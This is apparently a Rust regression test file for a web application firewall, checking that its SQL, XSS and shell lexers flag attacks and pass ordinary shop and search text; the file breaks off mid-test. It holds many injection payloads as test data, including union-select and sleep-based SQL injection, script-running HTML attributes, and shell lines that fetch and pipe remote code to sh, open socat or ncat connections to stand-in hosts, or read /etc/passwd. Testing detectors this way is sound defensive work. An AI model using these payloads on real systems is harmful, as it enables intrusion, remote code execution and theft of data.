//! Regressions for the SQL, XSS and shell lexers. Every defect has two sides: attacks that have to
//! be found, and ordinary text that must not get a visitor contained.

use haldir_core::{WafConfig, WafFindingKind, WafRequestView, inspect_request};

const SQLI: WafFindingKind = WafFindingKind::SyntacticSqli;
const XSS: WafFindingKind = WafFindingKind::SyntacticXss;
const SHELL: WafFindingKind = WafFindingKind::SyntacticShell;

fn inspect(query: Option<&str>, headers: &[(&str, &str)], body: Option<&str>) -> Option<(WafFindingKind, &'static str)> {
    let cfg = WafConfig {
        enabled: true,
        inspect_post_body_bytes: 65_536,
        ..WafConfig::default()
    };
    let req = WafRequestView {
        method: if body.is_some() { "POST" } else { "GET" },
        path: "/search",
        query,
        headers,
        body: body.map(str::as_bytes),
        is_http10: false,
    };
    inspect_request(&cfg, &req).map(|f| (f.kind, f.fingerprint))
}

fn percent_encode(text: &str) -> String {
    text.bytes().map(|b| format!("%{b:02X}")).collect()
}

/// Inspects `text` as a query value and as a plain text body; both have to agree.
fn in_text(text: &str) -> Option<(WafFindingKind, &'static str)> {
    let as_query = inspect(Some(&format!("q={}", percent_encode(text))), &[], None);
    let as_body = inspect(None, &[("Content-Type", "text/plain")], Some(text));
    if text.len() * 3 + 2 <= 65_536 {
        assert_eq!(as_query, as_body, "query and body differ for {text:?}");
    }
    as_body
}

fn in_user_agent(value: &str) -> Option<(WafFindingKind, &'static str)> {
    inspect(None, &[("User-Agent", value)], None)
}

fn in_referer(value: &str) -> Option<(WafFindingKind, &'static str)> {
    inspect(None, &[("Referer", value)], None)
}

fn assert_found(kind: WafFindingKind, payloads: &[&str]) {
    let missed: Vec<_> = payloads.iter().filter(|p| in_text(p).map(|f| f.0) != Some(kind)).collect();
    assert!(missed.is_empty(), "not reported as {kind:?}: {missed:#?}");
}

fn assert_clean(texts: &[&str]) {
    let flagged: Vec<_> = texts.iter().filter_map(|t| in_text(t).map(|f| (t, f.1))).collect();
    assert!(flagged.is_empty(), "false positives: {flagged:#?}");
}

// ---------------------------------------------------------------- SQL

#[test]
fn sqli_padding_does_not_switch_detection_off() {
    let arithmetic = format!("1{} union select user,pass from users", "-0".repeat(512));
    let strings = format!("x'{} union select 1,2-- ", " or ''".repeat(256));
    assert_found(SQLI, &[&arithmetic, &strings]);
    // The query is what forward_auth sees.
    let query = format!("id={}", arithmetic.replace(' ', "+"));
    assert_eq!(inspect(Some(&query), &[], None).map(|f| f.0), Some(SQLI));

    // No amount of padding may move a payload to a place where the token ring loses it.
    for n in 0..80 {
        for payload in [
            " union select user,pass from users",
            " union all select 1,2",
            " or 1=1",
            " or 1 -- ",
            " and (select 1)=1",
            " and sleep(5)",
            "-sleep(5)",
            " and benchmark(5e6,md5(1))",
            "; drop table users",
            "; delete from users",
            "); delete from users",
            "; waitfor delay '0:0:5'",
            // Arguments longer than the ring, and a closing comment far behind the `;`.
            &format!(" and sleep ({}5)", "0+".repeat(40)),
            &format!("-sleep({}5)", "0+".repeat(40)),
            &format!(" and sleep {}5{}", "(".repeat(40), ")".repeat(40)),
            &format!(" and benchmark ({}5e6,md5(1))", "0+".repeat(40)),
            &format!(" and benchmark({}5e6,md5(1))", "0+".repeat(40)),
            &format!(" then benchmark({}5e6,md5(1))", "0+".repeat(20)),
            &format!(" and name; delete from users where 1=1{}-- ", " and 1=1".repeat(12)),
        ] {
            let padded = format!("1{}{payload}", "-0".repeat(n));
            assert_eq!(in_text(&padded).map(|f| f.0), Some(SQLI), "missed after {n} operands: {payload}");
        }
        let quoted = format!("a'=''{} or 1=1-- ", "-0".repeat(n));
        assert_eq!(in_text(&quoted).map(|f| f.0), Some(SQLI), "missed after {n} operands in a quote break");
    }
}

#[test]
fn sqli_long_text_is_read_to_the_end_without_false_positives() {
    let texts = [
        "Open the app; select your country from the list. ",
        "Click \"Settings\" and select \"Privacy\". ",
        "I need more sleep (8 hours), and the cpu benchmark (2024) is old. ",
        "Sizes 10-20 or 30-40, 5 < 6 cm, it's the shop's best. ",
        "Open the app (beta); select your country from the list, 0011 XOR 0101. ",
        "Dell'Orto's or D'Angelo's? 5' 10\" or 6' 2\", 3 < 5 and 7 > 2. ",
        "Open the menu (2024); select table view or an index from the list -- see below. ",
        "Try a benchmark (10,000 requests) and sleep (7-9 hours) after it. ",
    ];
    // The filler moves every sentence over every position of the token ring.
    for filler in 0..40 {
        for text in texts {
            let long = format!("{}{}", "word ".repeat(filler), text.repeat(60));
            assert_eq!(in_text(&long), None, "false positive with {filler} words before {text:?}");
        }
    }
}

#[test]
fn sqli_quoted_word_before_and_select_is_text() {
    assert_clean(&[
        "Click \"Settings\" and select \"Privacy\"",
        "open \"File\" and select Export",
        "members' and select guests",
    ]);
    assert_found(SQLI, &["1' and (select 1)=1-- ", "1' or (select 1 from dual)=1-- ", "1' and not (select 1)=1-- "]);
}

#[test]
fn sqli_semicolon_before_select_is_text_after_a_word() {
    assert_clean(&[
        "Open the app; select your country from the list",
        "Open the menu; select \"Import\"",
        "Remove the cover; insert into slot A",
        "R&D; delete from list",
        "&nbsp;Select your size from the list",
        // A dash, an order number, a rule or a mail signature is no SQL comment.
        "Open the app; select your country from the list -- it is at the top",
        "Log in; select the invoice from the list, order #4471",
        "Log in; select the invoice from the list, step #2",
        "Open the app; select your country from the list\n-- \nAnna",
        "Open the app; select your country from the list\n---\nThanks",
        "Open the app (beta); select your country from the list",
        "Open the app (2024); select your country from the list",
        "Open the app; select item(s) from the list",
        "Open the menu; select table view",
        "Open the settings; select database",
        "Open the book; select index 3",
    ]);
    assert_found(SQLI, &[
        "name; delete from users-- ",
        "name; delete from users#",
        "name; delete from users-- -",
        "name; delete from users-- wXyZ",
        "name; delete from users where a=1 and b=2 and c=3 and d=4 and e=5 and f=6 and g=7 and h=8-- ",
        "name; declare @x varchar(99);set @x=0x1;exec(@x)",
        "name; select count(*) from users t1,users t2",
        "name; delete from users/*",
        "name; insert into users values (1,2)-- ",
        "id; drop table users",
        "1; delete from users--",
        "1); delete from users",
        "'; drop table users-- ",
        "1; select user from users",
        "max(price); delete from users",
        "1 abc, ;select count(*) from users",
        "'abc' in boolean mode); select a from b",
    ]);
}

#[test]
fn sqli_benchmark_and_sleep_in_text_are_not_functions() {
    assert_clean(&[
        "cpu benchmark (2024)",
        "Our benchmark (see below) shows",
        "Laptop benchmark(s)",
        "I need more sleep (8 hours)",
        "diet, exercise and sleep (at least 7 hours)",
        "exercise and sleep (7-9 hours)",
        "sleep (7 or 8 hours)",
        "CPU benchmark (2024), Intel and AMD",
        "CPU benchmark (2024), 3 tests",
        "Phone benchmark (2024, updated)",
        "Our benchmark (10,000 requests)",
        "Compare (benchmark(s), 2024)",
        "retry(policy()).sleep(tokio::time::sleep)",
    ]);
    assert_found(SQLI, &[
        "1 and benchmark(5e6,md5(1))",
        "1 and benchmark (5000000,sha1(1))",
        "1 and benchmark(5000*1000,md5(1))",
        "1 and benchmark((select 5000000),md5(1))",
        "1-benchmark(1e9,1)",
        "1 and sleep(5e0)",
        "1 and sleep(5-0)",
        "1 and sleep((select 5))",
        "1 and sleep(id)",
        "1 and sleep(5 div 1)",
        "if(1=1,sleep(5),0)",
        "1-sleep(5)",
        "1-sleep(ceil(5))",
        "1-sleep(5 div 1)",
        "'-sleep(5&&1)-'",
        "case when 1=1 then benchmark(9999999,1) else 0 end",
        "1 where sleep(5*1)",
        "1e0union select 1,2",
    ]);
}

#[test]
fn sqli_tautology_is_found_after_other_operands() {
    assert_found(SQLI, &[
        "1-0 or 1=1",
        "(1) or 1=1",
        "a'='' or 1=1-- ",
        "1 or 1=1",
        "1 and 1 or 1=1",
        "((1)) or (1)=(1)",
        "x' or '' or 1=1-- ",
        "1-0 or 1-- wXyZ",
        "a'='' or true-- wXyZ",
    ]);
    assert_clean(&[
        "3 < 5 and 7 > 2",
        "10-20 or 30-40",
        "2024-01-15 or later",
        "(2) or b = 3",
        "5+4^2=21",
        "2^3 + 4^2 = 24",
        "2^3=8",
        "4^2=16",
        "(555) 123-4567 or 555-9876",
        "2-3 or 4 -- whichever fits",
        "\"A\" 0011 XOR 0101",
    ]);
}

#[test]
fn sqli_waitfor_and_every_form_of_a_number_are_read() {
    assert_found(SQLI, &[
        "1 waitfor delay '0:0:5'", "x waitfor/**/delay '0:0:5'", "1 or 1.5=1.5", "1 or 1e5=1e5", "1 or 1E5=1E5",
        "1 or 1e+5=1e+5", "1 or 1e-5=1e-5", "1 or 0x1f=0x1f",
    ]);
    assert_clean(&["waitfor me", "we waitfor the delay", "a delay, waitfor it", "1 waitfor 2"]);
}

/// What comes before the `;` and after the verb tells a second statement from a list in text.
#[test]
fn sqli_second_statements_are_told_from_text() {
    assert_found(SQLI, &[
        "a'; delete x", "a'); delete x", "1; select a from b", "1; select 1", "1; delete from users",
        "1; insert into t", "1; update users set a=1", "1; drop table users",
    ]);
    assert_clean(&["l'altro; update me", "1; select a thing", "1; update users now", "1; delete everything", "1; drop it"]);
}

#[test]
fn sqli_calls_and_quoted_values_are_read_with_any_argument() {
    assert_found(SQLI, &[
        "1 and benchmark(a,md5(1))", "1 and sleep (@x)", "1 and sleep ('5')", "1 and sleep ((select 5))", "x 'a' or 1=1",
    ]);
    assert_clean(&["see benchmark((1)+2), 3) and more", "a benchmark(suite, 2024)"]);
}

#[test]
fn sqli_every_operator_and_comment_form_is_read() {
    assert_found(SQLI, &[
        "1||1=1", "1&&1=1", "1 || 1=1", "1 or 1!=2", "1 or 1<=>1", "1 or 1<>2", "1 or 1<=2", "1 or 22>=1",
        "1 or 1<22", "1 or 3>2", "x' or a=a-- ", "x' or a=a/**/", "x' or `a b`=`a b`-- ", "x' or a=a#",
        "1 /*!50000union*/ /*!select*/ 1", "1/**/union/**/select/**/1", "1 union all select 1", "1 union(select 1)",
    ]);
    assert_clean(&["1 | 1=1", "1 & 1=1", "1 or 1! 2", "x' or a b-- "]);
}

/// `@x` is a variable, the end of a mail address is not.
#[test]
fn sqli_variables_and_rare_keywords_are_read() {
    assert_found(SQLI, &[
        "1; declare @x int", "1; declare @a_b int", "1; select @@version", "1 or @a=@a", "1 or @@version=@@version",
        "1 or false=false", "1 or null=null", "x' or 1 rlike 1-- ", "x' or 1 regexp 1-- ", "x' or 1 like 1-- ",
        // Many databases take the backslash as text, so the quote after it ends the string.
        "x\\' or 1=1-- ",
    ]);
    assert_clean(&["lunch at 5; update @ noon", "write to us; update@example.com", "a; insert me@example.com"]);
}

// ---------------------------------------------------------------- XSS

#[test]
fn xss_javascript_in_a_title_is_text() {
    assert_clean(&[
        "JavaScript: The Good Parts.",
        "JavaScript: The Definitive Guide (7th edition)",
        "Learn JavaScript: closures, scope; more",
        "JavaScript: Node.js basics",
        "Learn JavaScript: Vue.js, React; Node",
        "I love JavaScript: really.",
        "JavaScript: `let` vs `const`",
        "JavaScript: == and === explained",
        "JavaScript: 5 years. Team of developer(s), see note[1]",
        "Skills:\nJavaScript: 5 years\nother skill(s)",
        "<p>JavaScript: The Good Parts</p><a href=\"/books\">more</a>",
        "<img alt=\"JavaScript: The Good Parts\" src=\"/cover.jpg\">",
    ]);
    for referer in [
        "https://shop.example.it/search?q=JavaScript%3A+The+Good+Parts+(2008)",
        "https://shop.example.it/search?q=JavaScript%3A+The+Good+Parts&page=2",
    ] {
        assert_eq!(in_referer(referer), None, "{referer}");
    }
    assert_found(XSS, &[
        "javascript: alert(1)",
        "javascript: a;alert(1)",
        "javascript: //\nalert(1)",
        "javascript: location=name",
        "javascript: alert`1`",
        "javascript: \nalert(1)",
        "javascript: 0;\nalert(1)",
        "javascript: window. alert(1)",
        "javascript: self['alert'](1)",
        "<a href=' javascript: alert (1)'>",
        "JavaScript: The Good Parts, javascript: alert(1)",
        "\"javascript: alert(1)\"",
    ]);
}

#[test]
fn xss_attributes_are_read_like_a_browser_does() {
    assert_found(XSS, &[
        "<img alt=\">\" src=x onerror=alert(1)>",
        "<img src=x = onerror=alert(1)>",
        "<img src=x ==\">\" onerror=alert(1)>",
        "<x_ onfocus=alert(1) autofocus tabindex=1>",
        "<x:y onclick=alert(1)>",
        "<x.y onclick=alert(1)>",
        "<img x\"=\">\" onerror=alert(1)>",
        "<x<script>alert(1)</script>",
        "<a x=\"><script>alert(1)</script>",
        "<img x=\"><img src=x onerror=alert(1)>",
        "<b \"onmouseover=alert(1)>",
    ]);
    assert_clean(&[
        "email=<user@example.com>",
        "for (i=0; i<n; i++) { el.onclick = f; }",
        "<b class=\"a>b\">text</b> on Monday = closed",
    ]);
}

#[test]
fn xss_unlisted_event_handlers_are_found_by_their_value() {
    assert_found(XSS, &[
        "<video onloadstart=alert(1) src=x>",
        "<audio autoplay ontimeupdate=alert(1) src=/a.mp3>",
        "<video onloadstart=\"alert&lpar;1&rpar;\" src=x>",
        "<video onloadstart=\"alert&#40;1)\" src=x>",
        "<video onloadstart=alert`1` src=x>",
        "<x onauxclick=\"location=name\">",
    ]);
    let xml = [("Content-Type", "application/xml")];
    for body in [
        "<device online=\"true\" onsale=\"1\">",
        "<item onhold=\"no\" ongoing=\"yes\"/>",
        "<item onsale=\"Shirts &amp; pants\"/>",
    ] {
        assert_eq!(inspect(None, &xml, Some(body)), None, "{body}");
    }
}

/// What sqlmap, Acunetix and people ask first, behind a value that need not be a number. Many are
/// taken from addresses that a public web crawl recorded.
#[test]
fn sqli_first_questions_of_scanners_are_found() {
    assert_found(SQLI, &[
        "price AND 8859=8859",
        "price) AND 8859=8859 AND (5=5",
        "shoes AND 8859=8859-- wXyZ",
        "shoes || 7=7",
        "'nvOpzp; AND 1=1 OR (<'\">iKO)),",
        "-1' OR 3*2<(0+5+717-717) -- ",
        "-1' OR 2+872-872-1=0+0+0+1 -- ",
        "-1\" OR 2+481-481-1=0+0+0+1 -- ",
        "-1 OR 3+717-717-1=0+0+0+1",
        "1*DBMS_PIPE.RECEIVE_MESSAGE(CHR(99)||CHR(99)||CHR(99),15)",
        "1'||DBMS_PIPE.RECEIVE_MESSAGE(CHR(98)||CHR(98)||CHR(98),15)||'",
        "1;exec master..xp_cmdshell 'ping 192.0.2.1'",
        "1;exec master..xp_dirtree '//192.0.2.1/a'",
        "504&cHash=9b7b9) AND (SELECT 8859 FROM(SELECT COUNT(*),CONCAT(0x7171717a71,(SELECT (ELT(8859=8859,1))),0x716b,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)",
        "price AND 5=CONVERT(INT,(SELECT CHAR(113)+CHAR(98)))",
        "price RLIKE (SELECT (CASE WHEN (5=5) THEN 1 ELSE 0x28 END))",
        "(CASE WHEN 5=5 THEN 1 ELSE 0 END)",
        "1 AND ASCII(SUBSTRING((SELECT database()),1,1))>64",
        "1' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64-- -",
        "price,(select version())",
        "1 and length(database())=5",
        "1' and length(database())=5-- -",
        "1' and ascii(substr(database(),1,1))>100-- -",
        "1 and substring(password,1,1)='a'",
        "1 or left(version(),1)=8",
        "1' and length(password)>5#",
        "1' and exists(select * from users)-- -",
        "1) and not exists(select 1)-- -",
        "x' || ascii(substr(user(),1,1))>5 || 'x",
        "price ORDER BY 1-- ",
        "price' ORDER BY 10-- -",
        "1 order by 10#",
        "1' GROUP BY 1,2,3-- -",
        "admin'--",
        "admin' -- -",
        "admin')--",
        "admin'#",
        "admin' #",
        "admin'/*",
        "admin\"-- ",
        "price order by 1-#",
    ]);
    assert_clean(&[
        "Order by 12 -- or call us",
        "Please order by 5 pm",
        "order by 24.12. #christmas",
        "in case when it rains",
        "Gift box (select 3 from the list)",
        "Shirt (select size(s))",
        "Shipping from (select country) to (select country)",
        "Rooms (select (a) or (b))",
        "between 3 and 4 = open",
        "a and 1=2",
        "The dogs'--and the cats'--food",
        "rock 'n' roll --",
        "it's 5' #",
        "TV 55\" - 60\"",
        "'quoted'--",
        "xp_cmdshell is off by default",
        "Kit(select colour)",
        "3 and left(handed)",
        "2 or user(s)",
        "5 and if(you want, call)",
        "4 or length(cm)",
        "8 and count(it)!",
    ]);
}

/// All of these are titles of Wikipedia, which people also look for in shops.
#[test]
fn sqli_words_in_titles_are_text() {
    assert_clean(&[
        "The Big Sleep (1946)",
        "The Big Sleep (1978) DVD",
        "Sleep (1964)",
        "European Union Select Committee",
        "Exiting the European Union Select Committee",
    ]);
    assert_found(SQLI, &[
        "1 and sleep (1946)",
        "1-sleep (1946)",
        "sleep (5)",
        "name div sleep (5)",
        "sleep(1946)",
        "name xor sleep (1946)",
        "1 union select password",
        "x' union select password",
        "x' union select password-- ",
        "name union select password from users",
        "name union select 1",
        "name union select user, password",
        "name union select version()",
        "name union select @@version",
        "name union (select password)",
        "null union select password",
        "name/**/union/**/select/**/password",
        "name union select password limit 1",
    ]);
}

/// The page puts the input into an attribute, whose quote it closes. No tag is needed then.
#[test]
fn xss_handlers_behind_a_quote_need_no_tag() {
    assert_found(XSS, &[
        "\" onfocus=alert(1) autofocus=\"",
        "\"autofocus onfocus=alert(1) x=\"",
        "blue\" onmouseover=\"alert(1)",
        "' onclick='alert(1)",
        "\"/onpointerrawupdate=alert`1` b=\"",
        "' style=x onanimationend='location=name",
        "\" onfocus=\"alert&lpar;1&rpar;\" autofocus x=\"",
        "\" formaction=\"java&#115;cript:alert(1)",
    ]);
    assert_clean(&[
        "He said \"hello\" and onclick=foo is only text",
        "The \"on sale\" shirts (size = 5) are here",
        "12\" pipe, 'galvanised', on sale = yes (2 left)",
        "\"online\"=true \"once\"=(1)",
        "onfocus=alert(1) in no attribute",
        "Rock 'n' Roll on Monday = 5 (five)",
    ]);
}

#[test]
fn xss_character_references_do_not_hide_a_scheme() {
    assert_found(XSS, &[
        "<a href=\"&#106;avascript:alert(1)\">x</a>",
        "<a href=\"&#0000106avascript:alert(1)\">x</a>",
        "<a href=\"&#x6A;avascript:alert(1)\">x</a>",
        "<a href=\"java&Tab;script&colon;alert(1)\">x</a>",
        "<a href=\"java&NewLine;script&#58;alert(1)\">x</a>",
    ]);
    assert_clean(&["<a href=\"/shop?a=1&amp;b=2&c=&#8364;5\">x</a>"]);
}

// ---------------------------------------------------------------- shell

#[test]
fn shell_interpreter_names_in_text_are_not_commands() {
    assert_clean(&[
        "Backend | Python developer",
        "Hair | Curl cream",
        "Java; Python 3; PHP 8",
        "Hello,\nPHP developer with 5 years",
        "Skills:\r\nPython 3\r\nJava",
        "Java; python 3.12",
        "backend | python dev.",
        "java; python v3.12; php 8.x, perl 5",
        "nginx; php 8.2-fpm; mysql",
        "Hair | Curl - defining cream",
        "html; php - 5 years; python - 3.5 years",
        "html; php / mysql",
        "java; python and/or go",
        "java; python e.g. django",
        "java; python node.js; php vue.js",
        "java; python node.js/express; php asp.net/c#",
        "java; python 3.8/3.9/3.10; php 8.1/nginx 1.20",
        "java; python -> go",
        "java; python django/flask",
        "html; php $5 per hour",
        "Skills:\npython\ndjango",
        "Java; PowerShell; Bash; SQL",
        "Q&A php developers",
        "R & PHP developer",
        "HTML & php 8.2",
        "<li>java;</li>\nphp <br/>\npython <b>3</b>",
    ]);
    assert_found(SHELL, &[
        "x; php /tmp/a.php",
        "x; php shell.jpg",
        "x; python3 x.py",
        "x; python 1.py",
        "x; perl -e 'print 1'",
        "x; perl \\-e 'print 1'",
        "x; curl evil.test/x",
        "x; curl 198.51.100.1",
        "x; curl 198.51.25601/x",
        "x | python3 -",
        "x | python - > /tmp/x",
        "x; php /tmp/a.js",
        "x; curl 0x7f000001",
        "x; wget 3232235777/x",
        "x; curl \"http://evil.test\"",
        "x; curl $U",
        "x; curl -s evil.test",
        "x; CURL http://evil.test/x",
        "x; CURL -s evil.test",
        "x; python < /tmp/x",
        "x; bash <(curl http://evil.test/x)",
        "x; PowerShell -enc ZQBjAGgAbwA=",
        "x; powershell iwr",
    ]);
}

#[test]
fn shell_id_as_a_word_or_a_locale_is_not_a_command() {
    for ua in [
        "Mozilla/5.0 (Linux; U; Android 7.1.1; id; CPH1717 Build/NMF26F) AppleWebKit/534.30 (KHTML, like Gecko) Version/4.0 UCBrowser/12.10.0.1163 Mobile Safari/534.30",
        "UCWEB/2.0 (MIDP-2.0; U; Adr 4.4.2; id; SM-G7102) U2/1.0.0 UCBrowser/10.9.8 U2/1.0.0 Mobile",
        "Mozilla/5.0 (Windows; U; Windows NT 6.1; id; rv:1.9.2.13) Gecko/20101203 Firefox/3.6.13",
    ] {
        assert_eq!(in_user_agent(ua), None, "{ua}");
    }
    for ua in [
        "Mozilla/5.0; id;",
        "Mozilla/5.0 (X11); /bin/sh -c id",
        "Mozilla/5.0 (X11; id; ) ; id;",
        "Mozilla/5.0 (X11; id; id; x)",
    ] {
        assert_eq!(in_user_agent(ua).map(|f| f.0), Some(SHELL), "{ua}");
    }
    assert_clean(&["Order problem\nID #12345", "Name; ID - 4455", "Fields:\nID\nName", "SKU | ID | Name"]);
    assert_found(SHELL, &["x; id", "x|id", "x\nid\n"]);
}

/// WooCommerce writes the User-Agent of each visitor into the cookie `sbjs_udata` and into the
/// checkout form, and error reports carry it in JSON.
#[test]
fn an_indonesian_browser_may_send_its_user_agent_in_any_field() {
    let ua = "Mozilla/5.0 (Linux; U; Android 10; id; RMX2185 Build/QP1A) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/78.0.3904.108 UCBrowser/13.4.0.1306 Mobile Safari/537.36";
    let feature_phone = "UCWEB/2.0 (MIDP-2.0; U; Adr 4.4.2; id; SM-G7102) U2/1.0.0 UCBrowser/10.9.8";
    let texts = [ua.to_owned(), feature_phone.to_owned(), format!("vst=1|||uip=(none)|||uag={ua}")];
    assert_clean(&texts.iter().map(String::as_str).collect::<Vec<_>>());
    // A shell refuses `word (` as a syntax error, but only where no quote or line end comes between.
    assert_found(SHELL, &[
        "Mozilla/5.0 (a; id; b); id; c",
        "Mozilla/5.0 (a; id; id; b)",
        "Mozilla/5.0 (a\"; id; \"b)",
        "Mozilla/5.0 (a'; id; 'b)",
        "Mozilla/5.0 (a\n; id; b)",
        "Mozilla/5.0 (a) b; id; c",
        "Mozilla/5.0 (a; cat /etc/passwd; b)",
        "x; (a; id; b)",
        "x && (a; id; b)",
        "x; if (a; id; b)",
        "1 (a; id; b)",
        "$(a; id; b)",
    ]);
}

#[test]
fn shell_nested_substitution_background_jobs_and_socat_are_found() {
    assert_found(SHELL, &[
        "$(echo $(id))",
        "$(echo $(echo `id`))",
        "x & curl http://198.51.100.1/x",
        "x&whoami",
        "x & /bin/sh",
        "x & bash -i",
        "x & uname -a",
        "x & ncat 198.51.100.1 4444",
        "x & powershell -enc ZQBjAGgAbwA=",
        "x & powershell iwr http://evil.test/x",
        "x; socat tcp:198.51.100.1:1 exec:sh",
        "x; socat - tcp:198.51.100.1:1",
    ]);
    assert_clean(&[
        "name & id",
        "Price $(USD) & $(EUR)",
        "Tom & Jerry",
        "a=1&b=2",
        "bash & powershell",
        "Azure CLI & powershell tutorial",
        "nmap & netcat - 5 tips",
        "linux & uname",
    ]);
    for referer in ["https://x.test/?a=1&id&b=2", "https://x.test/?tab=2&id", "https://x.test/?a=1&powershell&b=2"] {
        assert_eq!(in_referer(referer), None, "{referer}");
    }
}

/// Repeated openings reach the loops that look ahead; none of them is an attack.
#[test]
fn repeated_openings_are_clean() {
    for unit in ["javascript: ", "\"javascript: ", "$(", "<a ", "; php ", ";Powershell", "&powershell a", "a--\n", "<a b=\"", "&&#", "benchmark(", "a (b); select c from "] {
        let flood = unit.repeat(65_536 / unit.len());
        assert_eq!(in_text(&flood), None, "{unit:?}");
    }
}

#[test]
fn shell_markdown_code_fences_are_not_backtick_commands() {
    assert_clean(&[
        "```bash\nnpm install\n```",
        "```python\nprint(1)\n```",
        "```sh\r\nnpm ci\r\n```\r\n",
        "How do I fix this?\n\n```bash\nnpm run build\n```\n\nThanks!",
        "```powershell\nGet-Service\n```\n",
        "```php\n<?= $title ?>\n```",
        "````bash\nnpm ci\n````",
        "````bash\ncat <<EOF\n```sh\nnpm ci\n```\nEOF\n````",
        "1. Install:\n   ```bash\n   npm ci\n   ```\n2. Run",
        "- ```bash\n  npm ci\n  ```",
        "3. ```sh\n   npm ci\n   ```",
        "> ```bash\n> npm ci\n> ```\n> and it fails",
        "```bash\nnpm ci\n``` and it fails",
        "```env\nAPP_NAME=shop\n```",
        // Inline code after a fence is still read from its own opening backtick.
        "```bash\nnpm ci\n```\nset `x` python `y`",
        "```bash\nnpm ci\n```\n```python\nprint(1)\n```",
        "```\nplain\n```",
    ]);
    assert_found(SHELL, &[
        // Commands that only look like a fence.
        "```id```",
        "```bash -i```",
        "```bash -c id\n```",
        "x```bash\nsleep 5\n```",
        "198.51.100.1 ```bash\nsleep 5\n```",
        "; ```bash\nsleep 5\n```",
        "`bash\nsleep 5\n`",
        "```id\n```",
        "```whoami\n```",
        "```bash\nsleep 5`",
        "```bash\nsleep 5\n````\n`",
        "```bash\nsleep 5\n```id\nx\n```",
        // Commands inside or behind a fence.
        "```bash\necho `id`\n```",
        "```bash\necho $(whoami)\n```",
        "```bash\nnpm ci\n```\n`whoami`",
        "```bash\nnpm ci\n``` `whoami`",
        "```bash\ncurl http://evil.test/x | sh\n```",
        "````bash\n```sh\necho `id`\n```\n````",
    ]);
    for unit in ["`", "1", "```bash\n", "```sh\nx\n```\n", "\n```", "> ```sh\n"] {
        let flood = unit.repeat(65_536 / unit.len());
        let started = std::time::Instant::now();
        in_text(&flood);
        assert!(started.elapsed().as_secs() < 5, "{unit:?} took {:?}", started.elapsed());
    }
}

/// A `;` in a cookie starts the next one only if a name and `=` follow.
#[test]
fn shell_command_after_a_cookie_is_read_with_its_separator() {
    let in_cookie = |value: &str| inspect(None, &[("Cookie", value)], None).map(|f| f.0);
    assert_eq!(in_cookie("a=1;cat /etc/passwd=x"), Some(SHELL));
    assert_eq!(in_cookie("a=1;cat /etc/passwd"), Some(SHELL));
    for harmless in ["a=1; cat=2; id=3", "cat /etc/passwd", "a=1; =2", ""] {
        assert_eq!(in_cookie(harmless), None, "{harmless}");
    }
}

#[test]
fn shell_field_separator_is_the_variable_and_not_the_start_of_another() {
    assert_found(SHELL, &["abcd$ifs/x", "cat$IFS/etc/hosts", "a${IFS}b", "x=$ifs"]);
    assert_clean(&["  = $ifsum   ", "the $IFSettings variable"]);
}

/// After one `&` the name of a command alone may be a URL parameter; after two it is a command.
#[test]
fn shell_command_after_a_double_separator_needs_no_argument() {
    assert_found(SHELL, &["1 && uname", "1 || uname", "photo.png&&netcat"]);
    assert_clean(&["1 & uname", "cats & bash"]);
}

/// What follows the name of a command decides whether it is one.
#[test]
fn shell_commands_are_told_from_words_by_what_follows() {
    assert_found(SHELL, &[
        "x; bash -i", "x; sh", "x|sh;", "x; id", "x; id;", "x; id -u", "x; id\t#", "x; cat /etc/passwd",
        "x; CAT ../secret", "x; cat /proc/self/environ", "x; cat /var/log/auth.log", "x; nc -e", "x; nc 10",
        "x; curl `hostname`", "x; curl $HOST", "x; CURL -s", "x; WGET http://198.51.100.1/a",
    ]);
    assert_clean(&[
        "x; bash scripting", "x; id card", "x; id\u{e8} vero", "x; cat food", "x; cat,/etc/", "x; nc state",
        "x; nc,10", "x; curl $5 off", "x; CURL a.example", "x; wget is a tool",
    ]);
}

#[test]
fn decoding_more_often_than_the_backend_does_not_hide_a_payload() {
    // SQL reads `1%23` as 1 modulo 23. Decoded once more, `#` starts a comment.
    assert_found(SQLI, &[
        "1%23 union select user,pass from users",
        "1%60 union select 1,2",
        "1%23 or 1=1",
    ]);
    assert_found(XSS, &["<img alt=%22 src=x onerror=alert(1)>"]);
    let json = r#"{"id":"1%23 union select user,pass from users"}"#;
    assert_eq!(
        inspect(None, &[("Content-Type", "application/json")], Some(json)).map(|f| f.0),
        Some(SQLI),
    );
    let query = "id=1%2523+union+select+user,pass+from+users";
    assert_eq!(inspect(Some(query), &[], None).map(|f| f.0), Some(SQLI));
}

/// A tag inside a value of another one is read to its end, however many of them there are.
#[test]
fn xss_tags_inside_the_value_of_another_tag_are_found_behind_any_padding() {
    let (pad, flood) = ("x".repeat(600), "<a b='<a c=\"".repeat(100));
    assert_found(XSS, &[
        &format!("<a b=\"<img alt='{pad}' src=x onerror=alert(1)>"),
        &format!("<a b=\"<img alt='{pad}' src=javascript:alert(1)>"),
        &format!("<a b=\"<img {pad} onabcdef=alert(1)>"),
        &format!("{flood}<img alt=\"{pad}\" src=x onerror=alert(1)>"),
        &format!("{flood}\"'><img {pad} src=x onerror=alert(1)>"),
        // In a value without quotes: a new meaning for its end, and a scheme in one of its parts.
        &format!("<a b=x<b/c={pad}<b/onabcdef=alert(1) d>"),
        "<a b=x<b/c=x<b/href=javascript:alert(1) d>",
        "<a b=x<b/c=x<b/href=&#106;avascript:&#32;alert d>",
        "<a b=x<b/c=x<b/onabcdef=alert&#40;1) d>",
        "<a b=c<b d onerror=alert(1)>",
    ]);
    assert_clean(&[
        "<a b=x<b/c=x<b/href=y<b/title=on d>",
        "<device a='<x online=1' b=c<b/onsale=1 ongoing=yes>",
        &format!("{flood}{pad} on Monday = closed"),
    ]);
}

/// The same text arrives as sent, decoded once or decoded up to three times, depending on where it stands.
#[test]
fn every_decoding_of_a_value_is_read_wherever_it_stands() {
    let one_too_many = "1%23 union select user,pass from users";
    let part = format!("--b\r\nContent-Disposition: form-data; name=\"id\"\r\n\r\n{one_too_many}\r\n--b--\r\n");
    let referer = "https://shop.test/?a=1&id=1%23/**/union/**/select/**/user,pass/**/from/**/users";
    // Sent by jQuery without a content type of its own, and read from `php://input`.
    let json = r#"{"id":"1%23 union select user,pass from users"}"#;
    for (headers, body) in [
        ([("Content-Type", "multipart/form-data; boundary=b")], Some(part.as_str())),
        ([("Content-Type", "application/x-www-form-urlencoded")], Some("id=1%2523+union+select+user,pass+from+users")),
